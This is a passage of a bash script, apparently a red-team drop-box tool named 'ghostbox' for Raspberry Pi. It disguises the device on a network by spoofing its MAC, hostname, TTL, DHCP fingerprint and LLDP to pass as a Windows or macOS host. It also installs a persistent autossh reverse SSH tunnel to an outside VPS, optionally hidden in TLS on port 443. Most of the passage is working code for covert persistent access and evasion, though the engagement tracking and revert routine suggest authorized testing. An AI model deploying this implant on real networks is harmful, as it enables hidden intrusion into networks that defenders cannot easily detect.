    ok "TTL=$(sysctl -n net.ipv4.ip_default_ttl) ts=$(sysctl -n net.ipv4.tcp_timestamps)"
}

strip_block() {
    local f=$1 tmp
    [[ -f $f ]] || return 0
    grep -qF "$2" "$f" || return 0
    tmp=$(mktemp)
    awk -v s="$2" -v e="$3" '$0 == s {skip = 1; next} $0 == e {skip = 0; next} !skip' "$f" >"$tmp"
    cat "$tmp" >"$f"
    rm -f "$tmp"
}

apply_dhcp() {
    local kind=$1 vendor='' prl='' nprl='' c
    case $kind in
        windows) vendor='MSFT 5.0'; prl=$PRL_WINDOWS ;;
        macos)   prl=$PRL_MACOS ;;
        linux)   prl=$PRL_LINUX ;;
        stock)   prl='' ;;
    esac
    nprl=${prl//,/ }
    say "DHCP fingerprint via $BACKEND_EFF: ${kind}"
    (( DRY )) && { note "would configure $BACKEND_EFF"; return 0; }

    case $BACKEND_EFF in
        networkd)
            nm_unmanage_persist
            install -d -m 0755 /etc/systemd/network
            {
                printf '# ghostbox managed\n[Match]\nName=%s\n\n[Network]\nDHCP=ipv4\n' "$IFACE"
                printf '\n[DHCPv4]\nClientIdentifier=mac\nSendHostname=yes\n'
                if [[ -n $HOST ]]; then printf 'Hostname=%s\n' "${HOST%%.local}"; fi
                if [[ -n $nprl ]]; then printf 'RequestOptions=%s\n' "$nprl"; fi
                if [[ -n $vendor ]]; then printf 'VendorClassIdentifier=%s\n' "$vendor"; fi
            } >"$NETD_FILE"
            chmod 0644 "$NETD_FILE"
            systemctl enable --now systemd-networkd >/dev/null 2>&1 || warn "could not start systemd-networkd"
            systemctl restart systemd-networkd >/dev/null 2>&1 || true
            ;;
        dhclient)
            install -d -m 0755 /etc/dhcp
            strip_block "$DHCP_CLIENT_CONF" '# >>> ghostbox >>>' '# <<< ghostbox <<<'
            touch "$DHCP_CLIENT_CONF"
            {
                printf '\n# >>> ghostbox >>>\n'
                if [[ -n $vendor ]]; then printf 'send vendor-class-identifier "%s";\n' "$vendor"; fi
                if [[ -n $prl ]]; then printf 'send dhcp-parameter-request-list %s;\n' "$prl"; fi
                if [[ -n $HOST ]]; then printf 'send host-name "%s";\n' "${HOST%%.local}"; fi
                printf '# <<< ghostbox <<<\n'
            } >>"$DHCP_CLIENT_CONF"
            ;;
        dhcpcd)
            strip_block "$DHCP_CD_CONF" '# >>> ghostbox >>>' '# <<< ghostbox <<<'
            {
                printf '\n# >>> ghostbox >>>\n'
                printf 'nohook hostname\n'
                if [[ -n $vendor ]]; then printf 'vendorclassid "%s"\n' "$vendor"; fi
                if [[ -n $prl ]]; then printf 'option param_req_list %s\n' "$prl"; fi
                if [[ -n $HOST ]]; then printf 'hostname "%s"\n' "${HOST%%.local}"; fi
                printf '# <<< ghostbox <<<\n'
            } >>"$DHCP_CD_CONF"
            systemctl restart dhcpcd >/dev/null 2>&1 || warn "dhcpcd restart failed"
            ;;
        nm)
            c=$(nm_conn)
            if [[ -z $c ]]; then warn "no NetworkManager connection for $IFACE"; return 0; fi
            nmcli con mod "$c" ipv4.dhcp-client-id mac >/dev/null 2>&1 || true
            nmcli con mod "$c" ipv4.dhcp-send-hostname yes >/dev/null 2>&1 || true
            if [[ -n $HOST ]]; then nmcli con mod "$c" ipv4.dhcp-hostname "${HOST%%.local}" >/dev/null 2>&1 || true; fi
            if [[ -n $vendor ]]; then
                nmcli con mod "$c" ipv4.dhcp-vendor-class-identifier "$vendor" >/dev/null 2>&1 ||
                    warn "nmcli lacks dhcp-vendor-class-identifier"
            fi
            warn "nm backend cannot set the request list; option 55 stays stock"
            ;;
        none) warn "no DHCP backend, fingerprint skipped" ;;
    esac
    ok "configured"
}

apply_tunnel() {
    local autossh_bin key connect_port=22 i
    autossh_bin=$(command -v autossh) || die "autossh missing (apt-get install -y autossh)"
    key=${SSH_KEY:-/root/.ssh/id_ed25519}
    [[ -r $key ]] || die "SSH key unreadable: $key"
    (( STUNNEL )) && connect_port=2222

    say "Tunnel $VPS_HOST:$RPORT -> 127.0.0.1:$LPORT (port $VPS_PORT${STUNNEL:+, TLS})"
    (( DRY )) && { note "would install tunnel units"; return 0; }

    if (( STUNNEL )); then
        need stunnel || need stunnel4 || die "stunnel missing (apt-get install -y stunnel4)"
        install -d -m 0755 /etc/stunnel
        cat >"$STUNNEL_CONF" <<EOF
# ghostbox managed
# Client side of the TLS wrapper. The VPS must run stunnel in server mode
# accepting TLS on ${VPS_PORT} and forwarding to 127.0.0.1:22, otherwise the
# tunnel never comes up. See the STUNNEL block in the script header.
[ssh]
client = yes
accept = 127.0.0.1:2222
connect = ${VPS_HOST}:${VPS_PORT}
EOF
        chmod 0644 "$STUNNEL_CONF"
        install -m 0644 /dev/stdin "$STUNNEL_UNIT" <<EOF
[Unit]
Description=ghostbox TLS wrapper
After=network-online.target
Wants=network-online.target

[Service]
ExecStart=$(command -v stunnel4 || command -v stunnel) $STUNNEL_CONF
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
EOF
        systemctl daemon-reload
        systemctl enable --now ghostbox-stunnel.service >/dev/null 2>&1 || warn "stunnel failed"
        sleep 1
    fi

    # HostKeyAlias keeps the stored key under the real name even though the
    # socket goes to loopback through stunnel.
    install -m 0644 /dev/stdin "$TUNNEL_UNIT" <<EOF
[Unit]
Description=ghostbox reverse SSH tunnel
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=0

[Service]
Type=simple
Environment=AUTOSSH_GATETIME=0
Environment=AUTOSSH_PORT=0
ExecStart=$autossh_bin -M 0 -N -T \\
    -o BatchMode=yes -o IdentitiesOnly=yes -o PasswordAuthentication=no \\
    -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/root/.ssh/known_hosts \\
    -o HostKeyAlias=$VPS_HOST \\
    -o ServerAliveInterval=60 -o ServerAliveCountMax=3 -o TCPKeepAlive=yes \\
    -o ConnectTimeout=10 -o ExitOnForwardFailure=yes -o LogLevel=ERROR \\
    -i $key -p $connect_port -R ${RPORT}:127.0.0.1:${LPORT} ${VPS_USER}@127.0.0.1
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF
    systemctl daemon-reload
    systemctl enable --now stealth-tunnel.service >/dev/null 2>&1 || true

    for i in $(seq 1 15); do
        if systemctl is-active --quiet stealth-tunnel.service; then ok "tunnel running"; return 0; fi
        sleep 1
    done
    warn "tunnel not active after 15s"
    return 1
}

apply_bootcheck() {
    (( BOOTCHECK )) || return 0
    say "boot check"
    (( DRY )) && { note "would install $BOOT_UNIT"; return 0; }
    install -m 0755 "$SELF" "$INSTALLED_SELF"
    install -m 0644 /dev/stdin "$BOOT_UNIT" <<EOF
[Unit]
Description=ghostbox post-boot state check
After=network-online.target ghostbox-mac.service
Wants=network-online.target

[Service]
Type=oneshot
ExecStart=$INSTALLED_SELF verify --quick --iface $IFACE
StandardOutput=append:$BOOT_LOG
StandardError=append:$BOOT_LOG

[Install]
WantedBy=multi-user.target
EOF
    systemctl daemon-reload
    systemctl enable ghostbox-bootcheck.service >/dev/null 2>&1 || warn "could not enable bootcheck"
    ok "logs to $BOOT_LOG each boot"
}

# ---------------------------------------------------------------- verify ----
VFAIL=0
vchk() {
    if (( $2 == 0 )); then printf '[PASS] %s%s\n' "$1" "${3:+ ($3)}"
    else printf '[FAIL] %s%s\n' "$1" "${3:+ ($3)}"; VFAIL=1; fi
}

# Run a command and record the result. Safe under set -e.
chk() {
    local label=$1 r=0; shift
    "$@" >/dev/null 2>&1 || r=1
    vchk "$label" "$r"
}

do_verify() {
    local id; id=${REVERT_ID:-$(current_id)}
    [[ -n $id ]] || die "no active engagement"
    ENG_PATH=$(eng_dir "$id")
    [[ -d $ENG_PATH ]] || die "engagement dir missing: $ENG_PATH"
    BACKEND_EFF=$(manifest_get "$id" BACKEND)
    [[ -n $BACKEND_EFF ]] || BACKEND_EFF=none
    [[ -n $IFACE ]] || IFACE=$(manifest_get "$id" IFACE)
    [[ -n $IFACE ]] || IFACE=$(default_iface)
    [[ -n $IFACE ]] || die "no interface"

    local want_mac want_host want_ttl want_ts want_prl want_vendor r
    want_mac=$(manifest_get "$id" MAC)
    want_host=$(manifest_get "$id" HOSTNAME)
    want_ttl=$(manifest_get "$id" TTL)
    want_ts=$(manifest_get "$id" TIMESTAMPS)
    want_vendor=''
    case $(manifest_get "$id" DHCP) in
        windows) want_prl=$PRL_WINDOWS; want_vendor='MSFT 5.0' ;;
        macos)   want_prl=$PRL_MACOS ;;
        linux)   want_prl=$PRL_LINUX ;;
        *)       want_prl='' ;;
    esac

    say "verify $id"
    say ""

    local cur; cur=$(get_mac "$IFACE")
    r=1; if [[ ${cur,,} == "${want_mac,,}" ]]; then r=0; fi
    vchk "mac matches manifest" "$r" "$cur"
    r=1; if mac_is_unicast "$cur"; then r=0; fi
    vchk "mac is unicast" "$r"

    local oui; oui=$(manifest_get "$id" OUI)
    if [[ -n $oui ]]; then
        r=1; if [[ ${cur,,} == "${oui,,}:"* ]]; then r=0; fi
        vchk "mac prefix is $oui" "$r"
    fi

    local t; t=$(sysctl -n net.ipv4.ip_default_ttl)
    r=1; if [[ $t == "$want_ttl" ]]; then r=0; fi
    vchk "ttl is $want_ttl" "$r" "$t"
    t=$(sysctl -n net.ipv4.tcp_timestamps)
    r=1; if [[ $t == "$want_ts" ]]; then r=0; fi
    vchk "timestamps is $want_ts" "$r" "$t"

    r=1; if [[ $(hostname) == "$want_host" ]]; then r=0; fi
    vchk "hostname is $want_host" "$r" "$(hostname)"

    if [[ -f "$ENG_PATH/identity/machine-id.bak" ]]; then
        r=1
        if [[ "$(cat /etc/machine-id)" != "$(cat "$ENG_PATH/identity/machine-id.bak")" ]]; then r=0; fi
        vchk "machine-id rotated" "$r"
    fi

    if [[ $(manifest_get "$id" PERSIST) == 1 ]]; then
        chk "udev .link installed" grep -q "MACAddress=$want_mac" "$LINK_FILE"
        chk "fallback unit enabled" systemctl is-enabled --quiet ghostbox-mac.service
    fi

    if (( QUICK )); then
        say ""
        if (( VFAIL )); then say "VERIFY FAILED"; exit 5; fi
        say "VERIFY PASSED (quick)"
        return 0
    fi

    say ""
    say "forcing a reconnect to test mac stability"
    ip link set dev "$IFACE" down; sleep 1; ip link set dev "$IFACE" up
    renew_lease "$IFACE"; sleep 6
    cur=$(get_mac "$IFACE")
    r=1; if [[ ${cur,,} == "${want_mac,,}" ]]; then r=0; fi
    vchk "mac survives reconnect" "$r" "$cur"

    if [[ -n $want_prl ]]; then
        say ""
        say "capturing one DHCP exchange (25s)"
        local cap got; cap=$(mktemp --suffix=.pcap)
        timeout 25 tcpdump -i "$IFACE" -w "$cap" -c 4 'port 67 or port 68' >/dev/null 2>&1 || true
        if [[ -s $cap ]]; then
            if need tshark; then
                got=$(tshark -r "$cap" -Y 'dhcp.option.dhcp == 3' -T fields \
                        -e dhcp.option.parameter_request_list_item 2>/dev/null | head -1 | tr ',' ' ')
                if [[ -n $got ]]; then
                    r=1; if [[ $got == "${want_prl//,/ }" ]]; then r=0; fi
                    vchk "option 55 matches profile" "$r" "$got"
                fi
                if [[ -n $want_vendor ]]; then
                    got=$(tshark -r "$cap" -Y 'dhcp.option.dhcp == 3' -T fields \
                            -e dhcp.option.vendor_class_id 2>/dev/null | head -1)
                    r=1; if [[ $got == "$want_vendor" ]]; then r=0; fi
                    vchk "option 60 is $want_vendor" "$r" "$got"
                fi
            else
                warn "tshark absent, weak option 60 check only"
                if [[ -n $want_vendor ]]; then
                    r=1
                    if tcpdump -r "$cap" -A 2>/dev/null | grep -qa "$want_vendor"; then r=0; fi
                    vchk "option 60 present" "$r"
                fi
            fi
        else
            warn "no DHCP traffic captured"
        fi
        rm -f "$cap"
    fi

    if [[ $(manifest_get "$id" LLDP) == 1 ]]; then
        say ""
        if timeout 12 tcpdump -i "$IFACE" -c 1 'ether proto 0x88cc' >/dev/null 2>&1
        then vchk "lldp frames emitted" 0; else vchk "lldp frames emitted" 1; fi
    fi

    say ""
    if (( VFAIL )); then say "VERIFY FAILED"; exit 5; fi
    say "VERIFY PASSED"
}

# ---------------------------------------------------------------- status ----
do_status() {
    local iface=${IFACE:-$(manifest_get "$(current_id)" IFACE)}
    iface=${iface:-$(default_iface)}
    local id; id=$(current_id)

    if (( JSON )); then
        printf '{"engagement":"%s","profile":"%s","iface":"%s","mac":"%s","hostname":"%s","ttl":%s,"timestamps":%s,"backend":"%s","identity":"%s","lldp":"%s","tunnel":"%s"}\n' \
            "$(json_esc "$id")" "$(json_esc "$(manifest_get "$id" PROFILE)")" \
            "$(json_esc "$iface")" "$(get_mac "$iface" 2>/dev/null || true)" \
            "$(json_esc "$(hostname)")" \
            "$(sysctl -n net.ipv4.ip_default_ttl 2>/dev/null || printf null)" \
            "$(sysctl -n net.ipv4.tcp_timestamps 2>/dev/null || printf null)" \
            "$(json_esc "$(manifest_get "$id" BACKEND)")" \
            "$(json_esc "$(manifest_get "$id" IDENTITY)")" \
            "$(json_esc "$(manifest_get "$id" LLDP)")" \
            "$(systemctl is-enabled --quiet stealth-tunnel.service 2>/dev/null && printf enabled || printf none)"
        return 0
    fi

    printf '\n=========================================\n  STATUS\n=========================================\n'
    printf '  Engagement:  %s\n' "${id:-none}"
    printf '  Profile:     %s\n' "$(manifest_get "$id" PROFILE)"
    printf '  Backend:     %s\n' "$(manifest_get "$id" BACKEND)"
    printf '  Interface:   %s\n' "${iface:-unknown}"
    if [[ -n $iface ]]; then printf '  MAC:         %s\n' "$(get_mac "$iface" 2>/dev/null || printf n/a)"; fi
    printf '  Hostname:    %s\n' "$(hostname)"
    printf '  machine-id:  %s\n' "$(cat /etc/machine-id 2>/dev/null || printf n/a)"
    printf '  TTL:         %s\n' "$(sysctl -n net.ipv4.ip_default_ttl 2>/dev/null || printf n/a)"
    printf '  Timestamps:  %s\n' "$(sysctl -n net.ipv4.tcp_timestamps 2>/dev/null || printf n/a)"
    printf '  LLDP:        %s\n' "$(systemctl is-active --quiet lldpd 2>/dev/null && printf advertising || printf off)"
    printf '  .link:       %s\n' "$( [[ -f $LINK_FILE ]] && printf present || printf absent)"
    printf '  bootcheck:   %s\n' "$(systemctl is-enabled --quiet ghostbox-bootcheck 2>/dev/null && printf enabled || printf no)"
    printf '  Tunnel:      %s\n' "$(systemctl is-active --quiet stealth-tunnel 2>/dev/null && printf up || printf down)"
    if [[ -n $id ]]; then
        printf '  Original:    %s / %s\n' \
            "$(cat "$(eng_dir "$id")/original_mac" 2>/dev/null || printf n/a)" \
            "$(cat "$(eng_dir "$id")/original_hostname" 2>/dev/null || printf n/a)"
        printf '  Seed:        %s\n' "$(manifest_get "$id" SEED)"
    fi
    printf '\n'
}

# -------------------------------------------------------------- preflight ----
do_check() {
    local fail=0 iface=${IFACE:-$(default_iface)} b drv p
    say "preflight"
    if [[ ${EUID:-$(id -u)} -ne 0 ]]; then warn "not root"; fail=1; fi
    for t in ip sysctl systemctl flock hostname od; do
        if ! need "$t"; then warn "missing: $t"; fail=1; fi
    done
    if [[ ! -w /etc/hosts ]]; then warn "/etc/hosts not writable"; fail=1; fi
    if [[ ! -d /run/systemd/system ]]; then warn "systemd not running"; fail=1; fi

    # CRLF: the file may have been through Windows on the way to the FAT
    # boot partition. Bash tolerates it badly in heredocs and case labels.
    if grep -q $'\r' "$SELF" 2>/dev/null; then
        warn "CRLF line endings - run: sed -i 's/\r\$//' $SELF"; fail=1
    fi

    # Kali ARM expands the root FS and self-reboots on first boot, and
    # generates SSH host keys then. Running earlier gives half-built state.
    if [[ ! -e /etc/ssh/ssh_host_ed25519_key ]]; then
        warn "no SSH host keys yet - first boot not finished, reboot and retry"; fail=1
    fi
    if ! ip -4 route show default 2>/dev/null | grep -q .; then
        warn "no default route - bring the box online first, apply needs packages"; fail=1
    fi

    need tcpdump || { warn "tcpdump absent - verify needs it"; fail=1; }
    need tshark || warn "tshark absent - verify falls back to weak checks"
    if (( LLDP )); then need lldpd || { warn "lldpd absent - LLDP will not work"; fail=1; }; fi

    if [[ -n $iface ]] && valid_iface "$iface"; then
        say "interface: $iface"
        is_wireless "$iface" && warn "$iface is wireless; brcmfmac may not hold a spoofed MAC"
        drv=$(basename "$(readlink -f "/sys/class/net/$iface/device/driver" 2>/dev/null)" 2>/dev/null || true)
        if [[ -n $drv ]]; then say "driver: $drv"; fi
    else
        warn "no usable interface (${iface:-none})"; fail=1
    fi

    b=${BACKEND:-auto}
    [[ $b == auto ]] && b=$(detect_backend)
    say "dhcp backend: $b"
    case $b in
        none)     warn "no DHCP backend, fingerprints will not work"; fail=1 ;;
        nm)       warn "nm cannot set the request list; prefer --backend networkd" ;;
        networkd) need systemctl || { warn "networkd needs systemd"; fail=1; } ;;
    esac
    case ${PROFILE:-windows} in
        windows|mac|macos|linux) [[ $b == networkd || $b == dhclient || $b == dhcpcd ]] || fail=1 ;;
    esac

    if [[ ${SETUP_SSH:-N} == Y ]]; then
        need autossh || { warn "autossh missing"; fail=1; }
        [[ -r ${SSH_KEY:-/root/.ssh/id_ed25519} ]] || { warn "SSH key unreadable"; fail=1; }
        if (( STUNNEL )); then need stunnel || need stunnel4 || { warn "stunnel missing"; fail=1; }; fi
    fi
    if (( BOOTCHECK )); then
        [[ -w /usr/local/sbin ]] || { warn "/usr/local/sbin not writable"; fail=1; }
    fi

    local id; id=$(current_id)
    [[ -n $id ]] && warn "engagement $id active (use --force)"

    (( fail )) && die_pre "checks failed"
    say "all checks passed"
}

# ------------------------------------------------------------------ setup ----
resolve_intent() {
    [[ -n $IFACE ]] || IFACE=$(default_iface)
    [[ -n $IFACE ]] || die "no interface, pass --iface"
    valid_iface "$IFACE" || die "no such interface: $IFACE"
    resolve_profile
    resolve_backend

    if [[ $PROFILE != custom ]]; then
        [[ -n $TTL_OVERRIDE ]] || TTL_OVERRIDE=$(profile_get "$PROFILE" ttl)
        [[ -n $TS_OVERRIDE ]]  || TS_OVERRIDE=$(profile_get "$PROFILE" ts)
        [[ -n $SPOOF_DHCP ]]   || SPOOF_DHCP=Y
    fi

    case ${SPOOF_DHCP,,} in
        y|yes|1) DHCP_KIND=$( [[ $PROFILE == custom ]] && printf stock || profile_get "$PROFILE" dhcp ) ;;
        *)       DHCP_KIND=off ;;
    esac
    if [[ $DHCP_KIND != off && $BACKEND_EFF == none ]]; then
        warn "no DHCP backend, fingerprint will no-op"
    fi

    if [[ -z $MAC ]]; then
        if [[ -n $OUI ]]; then
            valid_oui "$OUI" || die_usage "invalid OUI: $OUI"
            MAC="$OUI:$(rand_bytes3)"
        elif [[ $PROFILE == custom || $PROFILE == generic ]]; then
            MAC=$(random_la_mac)
        else
            OUI=$(pick_from "$(profile_get "$PROFILE" ouis)")
            MAC="$OUI:$(rand_bytes3)"
        fi
    fi
    [[ ${MAC,,} == random ]] && { MAC=$(random_la_mac); MAC_EXPLICIT=1; }
    valid_mac "$MAC" || die_usage "invalid MAC: $MAC"
    mac_is_unicast "$MAC" || warn "$MAC is multicast"

    if [[ -z $HOST || $HOST == auto ]]; then
        if [[ $PROFILE == custom ]]; then HOST="host-$(printf '%04x' $(( RANDOM & 0xffff )))"
        else HOST=$(profile_get "$PROFILE" hosts); fi
    fi
    valid_hostname "$HOST" || die_usage "invalid hostname: $HOST"

    [[ -n $TTL_OVERRIDE ]] || TTL_OVERRIDE=64
    [[ $TTL_OVERRIDE =~ ^[0-9]+$ ]] && (( TTL_OVERRIDE >= 1 && TTL_OVERRIDE <= 255 )) || die_usage "bad TTL"
    TTL_EFF=$TTL_OVERRIDE

    case ${TS_OVERRIDE,,} in
        on|1|yes) TS_EFF=1 ;;
        off|0|no) TS_EFF=0 ;;
        *) die_usage "bad --ts: $TS_OVERRIDE" ;;
    esac

    [[ -n $SETUP_SSH ]] || SETUP_SSH=N
    if [[ ${SETUP_SSH^^} == Y* ]]; then
        SETUP_SSH=Y
        [[ -n $VPS_HOST ]] || ask VPS_HOST "  VPS address: " ""
        [[ -n $VPS_HOST ]] || die "VPS address required"
        [[ -n $VPS_USER ]] || ask VPS_USER "  VPS user: " ""
        [[ -n $VPS_USER ]] || die "VPS user required"
        [[ -n $VPS_PORT ]] || VPS_PORT=443
        [[ -n $RPORT ]]    || RPORT=4444
        [[ -n $LPORT ]]    || LPORT=4444
        [[ -n $SSH_KEY ]]  || SSH_KEY=/root/.ssh/id_ed25519
        valid_port "$VPS_PORT" || die_usage "bad VPS port"
        valid_port "$RPORT"    || die_usage "bad remote port"
        valid_port "$LPORT"    || die_usage "bad local port"
        (( STUNNEL )) && warn "stunnel needs the VPS listening on $VPS_PORT, see header"
    else
        SETUP_SSH=N
    fi
}

print_plan() {
    say "-----------------------------------------"
    say "  PLAN"
    say "-----------------------------------------"
    note "profile:    $PROFILE"
    note "interface:  $IFACE"
    note "MAC:        $MAC${OUI:+ (oui $OUI)}"
    note "hostname:   $HOST"
    note "TTL:        $TTL_EFF   timestamps: $TS_EFF"
    note "backend:    $BACKEND_EFF"
    note "identity:   $IDENTITY   lldp: $LLDP   persist: $PERSIST"
    note "tunnel:     $SETUP_SSH${STUNNEL:+ +tls}   bootcheck: $BOOTCHECK"
    if [[ $SETUP_SSH == Y ]]; then note "  ->         $VPS_USER@$VPS_HOST:$VPS_PORT -R $RPORT:$LPORT"; fi
    note "seed:       $SEED"
    say ""
    note "all of this survives reboot. sync before powering down."
}

run_apply() {
    resolve_intent
    print_plan
    [[ -n ${SSH_CONNECTION:-} ]] && warn "on SSH: the link drops when $IFACE goes down"

    # Sanity: a factory Pi MAC here means this is a clean box and the spoof is
    # about to happen. Anything else means it has already been through the
    # script, or you are on the wrong host.
    local cur; cur=$(get_mac "$IFACE" 2>/dev/null || true)
    if is_pi_oui "$cur"; then
        note "factory Pi MAC detected ($cur), it will be replaced"
    else
        warn "current MAC is not a Pi OUI ($cur) - confirm you are on the right box"
    fi

    if (( DRY )); then
        note "dry run - nothing changed"
        return 0
    fi

    confirm "Apply?" || return 0
    open_engagement || return 1
    capture_originals
    write_manifest

    local step=1 total=3
    (( IDENTITY ))           && (( total++ ))
    [[ $SPOOF_DHCP != off ]] && (( total++ ))
    (( LLDP ))               && (( total++ ))
    [[ $SETUP_SSH == Y ]]    && (( total++ ))

    if (( IDENTITY )); then say "[$step/$total] identity"; identity_apply; (( step++ )); fi
    say "[$step/$total] MAC";      apply_mac "$MAC" || warn "MAC incomplete"; (( step++ ))
    say "[$step/$total] hostname"; apply_hostname "$HOST" || warn "hostname incomplete"; (( step++ ))
    say "[$step/$total] sysctl";   apply_sysctl; (( step++ ))
    if [[ $SPOOF_DHCP != off ]]; then say "[$step/$total] DHCP"; apply_dhcp "$DHCP_KIND"; (( step++ )); fi
    if (( LLDP )); then say "[$step/$total] LLDP"; lldp_apply; (( step++ )); fi
    if [[ $SETUP_SSH == Y ]]; then say "[$step/$total] tunnel"; apply_tunnel || true; (( step++ )); fi
    apply_bootcheck

    renew_lease "$IFACE"
    sync
    say ""
    do_status
    if (( PARANOID )); then say ""; do_verify; fi
    say "ready to deploy. sync done, power off when you are."
}

# ----------------------------------------------------------------- revert ----
do_revert() {
    local id=${REVERT_ID:-$(current_id)}
    [[ -n $id ]] || die "no active engagement"
    local d; d=$(eng_dir "$id")
    [[ -d $d ]] || die "engagement dir missing: $d"
    ENG_PATH=$d
    BACKEND_EFF=$(manifest_get "$id" BACKEND)
    [[ -n $BACKEND_EFF ]] || BACKEND_EFF=none
    confirm "Revert engagement $id?" || return 0

    local iface; iface=$(cat "$d/original_iface" 2>/dev/null || printf '%s' "$IFACE")
    say "Reverting $id"

    systemctl disable --now ghostbox-mac.service 2>/dev/null || true
    systemctl disable --now ghostbox-bootcheck.service 2>/dev/null || true
    systemctl disable --now stealth-tunnel.service 2>/dev/null || true
    systemctl disable --now ghostbox-stunnel.service 2>/dev/null || true
    rm -f "$MAC_UNIT" "$BOOT_UNIT" "$TUNNEL_UNIT" "$STUNNEL_UNIT" "$STUNNEL_CONF"
    rm -f "$LINK_FILE" "$INSTALLED_SELF" "$BOOT_LOG"
    systemctl daemon-reload 2>/dev/null || true
    ok "services and .link removed"

    strip_block "$DHCP_CD_CONF" '# >>> ghostbox >>>' '# <<< ghostbox <<<'
    strip_block "$DHCP_CLIENT_CONF" '# >>> ghostbox >>>' '# <<< ghostbox <<<'
    if [[ -f $d/network.bak ]]; then cp -a "$d/network.bak" "$NETD_FILE"; else rm -f "$NETD_FILE"; fi
    if [[ -f $d/link.bak ]]; then cp -a "$d/link.bak" "$LINK_FILE"; fi
    if [[ -f $d/dhcpcd.conf.bak ]]; then cp -a "$d/dhcpcd.conf.bak" "$DHCP_CD_CONF"; fi
    if [[ -f $d/dhclient.conf.bak ]]; then cp -a "$d/dhclient.conf.bak" "$DHCP_CLIENT_CONF"; fi
    if [[ $BACKEND_EFF == networkd ]] && need nmcli; then
        nm_remanage
        systemctl disable --now systemd-networkd >/dev/null 2>&1 || true
    fi
    ok "DHCP config restored"

    if [[ $(manifest_get "$id" LLDP) == 1 ]]; then lldp_revert; fi

    if [[ -f $d/original_mac && -n $iface ]] && valid_iface "$iface"; then
        if set_mac_raw "$iface" "$(cat "$d/original_mac")"; then ok "MAC restored"
        else warn "MAC restore failed"; fi
    fi
    if [[ -f $d/original_hostname ]]; then
        if set_hostname "$(cat "$d/original_hostname")"; then ok "hostname restored"
        else warn "hostname restore failed"; fi
    fi
    if [[ -f $d/hosts.bak ]]; then cat "$d/hosts.bak" >/etc/hosts; ok "/etc/hosts restored"; fi

    rm -f "$SYSCTL_FILE"; sysctl --system >/dev/null 2>&1 || true
    ok "sysctl defaults restored"

    if [[ $(manifest_get "$id" IDENTITY) == 1 ]]; then identity_revert; fi

    renew_lease "$iface"
    mv "$d" "$d.reverted" 2>/dev/null || true
    rm -f "$CURRENT_FILE"
    sync
    ok "engagement $id archived"
}

# ---------------------------------------------------------------- presets ----
preset_path() { printf '%s/%s.env' "$PRESET_DIR" "$1"; }

cmd_preset() {
    local action=${1-} name=${2-}
    case $action in
        save)
            require_root
            valid_label "$name" || die_usage "invalid preset name"
            install -d -m 0700 "$PRESET_DIR"
            resolve_intent
            {
                printf 'PROFILE=%q\n'    "$PROFILE"
                (( MAC_EXPLICIT )) && printf 'MAC=%q\n' "$MAC"
                printf 'OUI=%q\n'        "$OUI"
                printf 'HOST=%q\n'       "$HOST"
                printf 'TTL_OVERRIDE=%q\n' "$TTL_EFF"
                printf 'TS_OVERRIDE=%q\n'  "$TS_EFF"
                printf 'SPOOF_DHCP=%q\n' "$( [[ $DHCP_KIND == off ]] && printf N || printf Y )"
                printf 'BACKEND=%q\n'    "$BACKEND_EFF"
                printf 'IDENTITY=%q\n'   "$IDENTITY"
                printf 'LLDP=%q\n'       "$LLDP"
                printf 'SETUP_SSH=%q\n'  "$SETUP_SSH"
                printf 'STUNNEL=%q\n'    "$STUNNEL"
                printf 'VPS_HOST=%q\n'   "$VPS_HOST"
                printf 'VPS_USER=%q\n'   "$VPS_USER"
                printf 'VPS_PORT=%q\n'   "$VPS_PORT"
                printf 'RPORT=%q\n'      "$RPORT"
                printf 'LPORT=%q\n'      "$LPORT"
                (( MAC_EXPLICIT )) && printf 'SEED=%q\n' "$SEED"
                true
            } >"$(preset_path "$name")"
            chmod 0600 "$(preset_path "$name")"
            ok "preset saved: $name" ;;
        show)   cat "$(preset_path "$name")" ;;
        list)   ls -1 "$PRESET_DIR" 2>/dev/null | sed 's/\.env$//' || true ;;
        delete) require_root; rm -f "$(preset_path "$name")"; ok "deleted: $name" ;;
        *)      die_usage "preset needs save|load|show|list|delete" ;;
    esac
}

load_preset() {
    local f; f=$(preset_path "$1")
    [[ -f $f ]] || die "no such preset: $1"
    # shellcheck disable=SC1090
    . "$f"
    PRESET=$1
}

# ---------------------------------------------------------------- history ----
do_history() {
    [[ -d $STATE_ROOT/engagements ]] || { say "no engagements"; return 0; }
    local d id state
    for d in "$STATE_ROOT"/engagements/*; do
        [[ -d $d ]] || continue
        id=${d##*/} state=active
        [[ $id == *.reverted ]] && { id=${id%.reverted}; state=reverted; }
        printf '%-44s %-9s %s\n' "$id" "$state" \
            "$(grep -h '^APPLIED_AT=' "$d/manifest.env" 2>/dev/null | cut -d= -f2-)"
    done
}

# ------------------------------------------------------------------ args ----
parse_args() {
    local -a rest=()
    while (($#)); do
        case $1 in
            --preset) PRESET=${2:?}; shift 2 ;;
            *) rest+=("$1"); shift ;;
        esac
    done
    [[ -n $PRESET ]] && load_preset "$PRESET"
    set -- "${rest[@]}"

    while (($#)); do
        case $1 in
            apply|revert|status|check|verify|profiles|history|menu) CMD=$1; shift ;;
            preset) shift; cmd_preset "${1-}" "${2-}"; exit 0 ;;
            -h|--help) usage; exit 0 ;;
            --paranoid) PARANOID=1; IDENTITY=1; LLDP=1; BACKEND=networkd; BOOTCHECK=1
                        [[ -z $VPS_PORT ]] && VPS_PORT=443; shift ;;
            --quick|--post-boot) QUICK=1; shift ;;
            --enable-bootcheck) BOOTCHECK=1; shift ;;
            -p|--profile)  PROFILE=${2:?}; shift 2 ;;
            -i|--iface)    IFACE=${2:?}; shift 2 ;;
            -m|--mac)      MAC=${2:?}; MAC_EXPLICIT=1; shift 2 ;;
            --oui)         OUI=${2:?}; shift 2 ;;
            -H|--hostname) HOST=${2:?}; shift 2 ;;
            --ttl)         TTL_OVERRIDE=${2:?}; shift 2 ;;
            --ts)          TS_OVERRIDE=${2:?}; shift 2 ;;
            --backend)     BACKEND=${2:?}; shift 2 ;;
            --dhcp)        SPOOF_DHCP=Y; shift ;;
            --no-dhcp)     SPOOF_DHCP=N; shift ;;
            --identity)    IDENTITY=1; shift ;;
            --no-identity) IDENTITY=0; shift ;;
            --lldp)        LLDP=1; shift ;;
            --no-lldp)     LLDP=0; shift ;;
            --tunnel)      SETUP_SSH=Y; shift ;;
